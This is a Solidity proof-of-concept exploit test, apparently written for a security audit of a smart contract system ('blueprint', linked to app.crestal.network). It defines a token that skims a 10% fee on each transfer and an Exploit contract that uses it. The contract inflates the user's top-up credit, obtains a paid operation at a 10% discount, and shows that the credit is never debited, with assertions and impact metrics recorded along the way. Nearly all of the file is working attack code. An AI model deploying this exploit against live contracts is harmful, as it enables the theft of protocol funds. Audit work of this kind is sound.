// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FeeToken_9020_L02b2_r4 {
    string public name = "Fee Token";
    string public symbol = "FEE";
    uint8 public decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _move(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        require(allowed >= amount, "allowance");
        allowance[from][msg.sender] = allowed - amount;
        _move(from, to, amount);
        return true;
    }

    function _move(address from, address to, uint256 amount) internal {
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        // 10% fee skimmed on every transfer: protocol receives less than requested
        uint256 received = amount * 9 / 10;
        balanceOf[to] += received;
        totalSupply -= amount - received;
        emit Transfer(from, to, received);
    }
}

contract Exploit_9020_L02b2_r4 is ExhibitHarness {
    FeeToken_9020_L02b2_r4 feeToken;
    address attacker = makeAddr("attacker");
    address worker = makeAddr("worker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    bytes32 projId = bytes32(uint256(0xdeadbeef1));
    string prop = "proposal";
    string url = "https://app.crestal.network";

    function _setup() private {
        feeToken = new FeeToken_9020_L02b2_r4();
        feeToken.mint(attacker, 1_000e18);
        // admin registers the attacker's token as a payment address (no vetting of token behavior)
        blueprint.addPaymentAddress(address(feeToken));
        blueprint.setUpdateCreateAgentTokenCost(address(feeToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // admin must list the fee-on-transfer token as a payment address
        _setup();
        _attacker(attacker);
        _measureToken(address(feeToken));
        _protocol(feeWallet);

        // ---- Step 1: inflate userTopUpMp credit via fee-on-transfer token ----
        vm.startPrank(attacker);
        feeToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(feeToken), 100e18);
        vm.stopPrank();

        uint256 credited = blueprint.userTopUpMp(attacker, address(feeToken));
        uint256 received = feeToken.balanceOf(feeWallet);
        // Invariant #1 broken: credited balance (100e18) exceeds funds actually collected (90e18)
        assertTrue(credited > received, "no accounting inflation");
        assertEq(credited, 100e18, "credit not full amount");
        assertEq(received, 90e18, "fee wallet received full amount?");
        _impact("broken_invariant", 1); // userTopUpMp credit != tokens actually collected
        _impact("accounting_inflation", 10e18); // 10e18 phantom credit created for free

        // ---- Step 2: consume via updateWorkerDeploymentConfig on a real request ----
        vm.startPrank(attacker);
        bytes32 reqId = blueprint.createAgentWithToken(projId, prop, address(0), url, address(feeToken));
        vm.stopPrank();
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projId, reqId);

        uint256 walletBefore = feeToken.balanceOf(feeWallet);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfig(address(feeToken), projId, reqId, "newConfig");
        uint256 actuallyPaid = feeToken.balanceOf(feeWallet) - walletBefore;

        // Invariant #2 broken: op cost is 100e18 but only 90e18 actually reached the protocol,
        // yet the operation succeeds — the attacker obtains the paid service at a 10% discount
        assertTrue(actuallyPaid < 100e18, "no underpayment via fee-on-transfer token");
        assertEq(actuallyPaid, 90e18, "protocol charged full cost in real tokens?");
        _impact("broken_invariant", 2); // recorded op cost (100e18) != tokens actually received (90e18)
        _impact("protocol_underpayment", 10e18); // 10e18 shortfall per paid operation

        // Invariant #3 broken: the inflated userTopUpMp credit is never debited by
        // updateWorkerDeploymentConfigCommon — top-up accounting is disconnected from payments
        assertEq(
            blueprint.userTopUpMp(attacker, address(feeToken)),
            100e18,
            "userTopUpMp credit was consumed/debited"
        );
        _impact("broken_invariant", 3); // userTopUpMp never debited on paid operations
    }
}
